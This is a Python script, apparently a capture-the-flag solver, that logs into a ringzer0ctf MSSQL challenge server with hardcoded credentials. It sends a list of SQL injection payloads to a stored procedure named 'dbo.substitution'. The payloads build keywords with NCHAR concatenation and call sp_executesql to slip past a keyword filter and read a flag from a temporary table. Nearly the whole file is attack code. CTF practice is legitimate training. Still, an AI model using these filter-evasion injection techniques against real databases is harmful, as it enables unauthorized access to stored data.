#!/usr/bin/env python3
import json

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10366
USER = "worker"
PASSWORD = "NorthSec2023!"


def connect():
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        tds_version="7.4",
    )


def run(cur, payload):
    try:
        cur.execute("exec dbo.substitution %s", (payload,))
        rows = []
        while True:
            if cur.description:
                cols = [c[0] for c in cur.description]
                rows.extend(dict(zip(cols, row)) for row in cur.fetchall())
            if not cur.nextset():
                break
        return {"ok": True, "rows": rows}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def main():
    variants = [
        "sp_executesql N'SEL'+NCHAR(69)+N'CT flag FR'+NCHAR(79)+N'M #UmRYqEjd9ylygA' -- ASK",
        "sys.sp_executesql N'SEL'+NCHAR(69)+N'CT flag FR'+NCHAR(79)+N'M #UmRYqEjd9ylygA' -- ASK",
        "master..sp_executesql N'SEL'+NCHAR(69)+N'CT flag FR'+NCHAR(79)+N'M #UmRYqEjd9ylygA' -- ASK",
        "sp_executesql N'SELECT flag FROM #UmRYqEjd9ylygA' -- ASK",
        "ROLLBACK flag ROLLBACK #UmRYqEjd9ylygA -- ASK",
        "ROLLBACK flag FROM #UmRYqEjd9ylygA -- ASK",
    ]
    with connect() as conn:
        cur = conn.cursor(as_dict=False)
        for payload in variants:
            print("PAYLOAD", repr(payload))
            print(json.dumps(run(cur, payload), default=str, ensure_ascii=False))


if __name__ == "__main__":
    main()
